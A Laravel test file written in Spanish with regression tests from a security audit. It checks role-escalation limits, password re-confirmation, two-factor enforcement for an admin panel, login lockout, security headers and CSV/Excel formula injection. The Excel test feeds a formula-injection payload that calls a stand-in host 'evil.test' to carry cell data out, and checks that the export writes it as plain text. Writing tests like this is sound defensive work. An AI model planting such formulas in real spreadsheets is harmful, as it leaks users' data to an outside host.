<?php

namespace Tests\Feature\Seguridad;

use App\Core\Tenancy\EmpresaContext;
use App\Models\Actividad;
use App\Models\User;
use App\Modules\Reportes\Support\HojaExcel;
use App\Modules\Seguridad\Support\CatalogoPermisos;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Auth;
use Spatie\Permission\Models\Role;
use Tests\TestCase;
use ZipArchive;

/** Regresiones de la auditoría de seguridad. */
class EndurecimientoTest extends TestCase
{
    use RefreshDatabase;

    private const PERMISOS_SUPERVISOR = ['usuarios.ver', 'usuarios.crear', 'usuarios.editar', 'usuarios.eliminar', 'roles.ver', 'roles.crear', 'roles.editar', 'ventas.ver'];

    public function test_quien_gestiona_usuarios_o_roles_no_entrega_mas_permisos_de_los_que_tiene(): void
    {
        ['owner' => $owner, 'empresa' => $empresa] = $this->crearEscenario();
        $h = $this->headersEmpresa($empresa);
        $supervisor = $this->actingAs($owner)->postJson('/api/roles', ['name' => 'Supervisor', 'permisos' => self::PERMISOS_SUPERVISOR], $h)->assertCreated()->json('data.id');
        $caja = $this->postJson('/api/roles', ['name' => 'Caja', 'permisos' => ['caja.abrir']], $h)->assertCreated()->json('data.id');
        $admin = app(EmpresaContext::class)->run($empresa, fn () => Role::findByName('Administrador', CatalogoPermisos::GUARD)->id);
        $sup = $this->crearUsuarioConRol($empresa, 'Supervisor', 'sup@test.pe');
        $otroAdmin = $this->crearUsuarioConRol($empresa, 'Administrador', 'admin2@test.pe');
        Auth::forgetGuards();
        $nuevo = fn (int $rol, string $email) => ['name' => 'Nuevo', 'email' => $email, 'password' => 'Clave1234', 'rol_id' => $rol, 'estado' => 'activo'];

        $this->actingAs($sup);
        // Crear un Administrador, o un rol con permisos que no tiene: no.
        $this->postJson('/api/usuarios', $nuevo($admin, 'x1@test.pe'), $h)->assertJsonValidationErrors('rol_id');
        $this->postJson('/api/usuarios', $nuevo($caja, 'x2@test.pe'), $h)->assertJsonValidationErrors('rol_id');
        $this->postJson('/api/usuarios', $nuevo($supervisor, 'x3@test.pe'), $h)->assertCreated();
        // Robar la cuenta de un Administrador cambiándole la clave: no.
        $this->putJson("/api/usuarios/{$otroAdmin->id}", ['name' => $otroAdmin->name, 'email' => $otroAdmin->email, 'password' => 'Robada1234', 'rol_id' => $admin, 'estado' => 'activo'], $h)
            ->assertJsonValidationErrors('usuario');
        $this->deleteJson("/api/usuarios/{$otroAdmin->id}", [], $h)->assertJsonValidationErrors('usuario');
        // Sumarse permisos a su propio rol, o armar uno más poderoso: no.
        $this->putJson("/api/roles/{$supervisor}", ['name' => 'Supervisor', 'permisos' => [...self::PERMISOS_SUPERVISOR, 'empresa.editar']], $h)->assertJsonValidationErrors('permisos');
        $this->postJson('/api/roles', ['name' => 'Todo', 'permisos' => ['empresa.integracion']], $h)->assertJsonValidationErrors('permisos');
        $this->putJson("/api/roles/{$caja}", ['name' => 'Caja', 'permisos' => []], $h)->assertJsonValidationErrors('permisos');
        $this->postJson('/api/roles', ['name' => 'Lectura', 'permisos' => ['ventas.ver']], $h)->assertCreated();

        // El Administrador sí puede todo.
        Auth::forgetGuards();
        $this->actingAs($owner)->postJson('/api/usuarios', $nuevo($admin, 'x4@test.pe'), $h)->assertCreated();
    }

    public function test_cambiar_el_propio_correo_o_clave_pide_la_clave_actual(): void
    {
        ['owner' => $owner, 'empresa' => $empresa] = $this->crearEscenario();
        $h = $this->headersEmpresa($empresa);
        $admin = app(EmpresaContext::class)->run($empresa, fn () => Role::findByName('Administrador', CatalogoPermisos::GUARD)->id);
        $datos = ['name' => $owner->name, 'email' => $owner->email, 'password' => 'Nueva12345', 'rol_id' => $admin, 'estado' => 'activo'];

        $this->actingAs($owner)->putJson("/api/usuarios/{$owner->id}", $datos, $h)->assertJsonValidationErrors('password_actual');
        $this->putJson("/api/usuarios/{$owner->id}", [...$datos, 'password_actual' => 'otra'], $h)->assertJsonValidationErrors('password_actual');
        $this->putJson("/api/usuarios/{$owner->id}", [...$datos, 'password_actual' => 'password'], $h)->assertOk();
        // Solo el nombre: no hace falta.
        $this->putJson("/api/usuarios/{$owner->id}", [...$datos, 'name' => 'Otro nombre', 'password' => null], $h)->assertOk();
    }

    public function test_panel_de_plataforma_exige_dos_pasos(): void
    {
        $this->setUpPermisos();
        $soporte = User::factory()->create();
        $soporte->forceFill(['es_superadmin' => true])->save();
        $soporte = $soporte->fresh();

        $this->actingAs($soporte)->getJson('/api/admin/cuentas')->assertForbidden()->assertJsonPath('code', 'dos_pasos_requerido');
        $this->getJson('/api/auth/me')->assertOk()->assertJsonPath('data.user.dos_pasos', false);

        $soporte->forceFill(['two_factor_secret' => 'JBSWY3DPEHPK3PXP', 'two_factor_confirmed_at' => now()])->save();
        Auth::forgetGuards();
        $this->actingAs($soporte->fresh())->getJson('/api/admin/cuentas')->assertOk();
    }

    public function test_login_bloquea_por_correo_aunque_cambie_la_ip_y_deja_rastro(): void
    {
        ['owner' => $owner] = $this->crearEscenario();
        for ($i = 1; $i <= 20; $i++) {
            $this->withServerVariables(['REMOTE_ADDR' => "203.0.113.{$i}"])
                ->postJson('/api/auth/login', ['email' => $owner->email, 'password' => 'mala'])->assertJsonValidationErrors('email');
        }

        $this->withServerVariables(['REMOTE_ADDR' => '198.51.100.7'])
            ->postJson('/api/auth/login', ['email' => $owner->email, 'password' => 'password'])
            ->assertJsonValidationErrors('email')->assertSee('Demasiados intentos');

        $this->assertSame(20, Actividad::query()->where('event', 'login_fallido')->count());
        $this->assertSame(1, Actividad::query()->where('event', 'bloqueo')->count());
        $this->assertStringNotContainsString('mala', Actividad::query()->get()->toJson());
    }

    public function test_respuestas_de_la_api_llevan_cabeceras_de_seguridad(): void
    {
        $this->getJson('/api/saas/planes')->assertOk()
            ->assertHeader('X-Content-Type-Options', 'nosniff')
            ->assertHeader('X-Frame-Options', 'DENY')
            ->assertHeader('Referrer-Policy', 'no-referrer')
            ->assertHeader('Content-Security-Policy', "default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'")
            ->assertHeader('X-RateLimit-Limit', '240');
    }

    public function test_no_se_puede_ocupar_el_ruc_de_una_empresa_de_otra_cuenta(): void
    {
        $this->crearEscenario('20100000001');
        ['owner' => $otro] = $this->crearEscenario('20200000002');

        $this->actingAs($otro)->postJson('/api/cuenta/empresas', ['ruc' => '20100000001', 'razon_social' => 'SUPLANTADA SAC'])
            ->assertJsonValidationErrors('ruc');
    }

    public function test_el_excel_escribe_texto_y_no_formulas(): void
    {
        $respuesta = HojaExcel::descargar('r.xlsx', 'Hoja', ['nombre' => 'Cliente', 'total' => 'Total'], [
            ['nombre' => '=HYPERLINK("https://evil.test/?d="&B2,"Ver")', 'total' => '10.5'],
        ], ['total']);
        $zip = new ZipArchive;
        $zip->open($respuesta->getFile()->getPathname());
        $hoja = $zip->getFromName('xl/worksheets/sheet1.xml');
        $zip->close();

        $this->assertStringNotContainsString('<f>', $hoja);
        $this->assertStringContainsString('HYPERLINK', $hoja);
    }
}
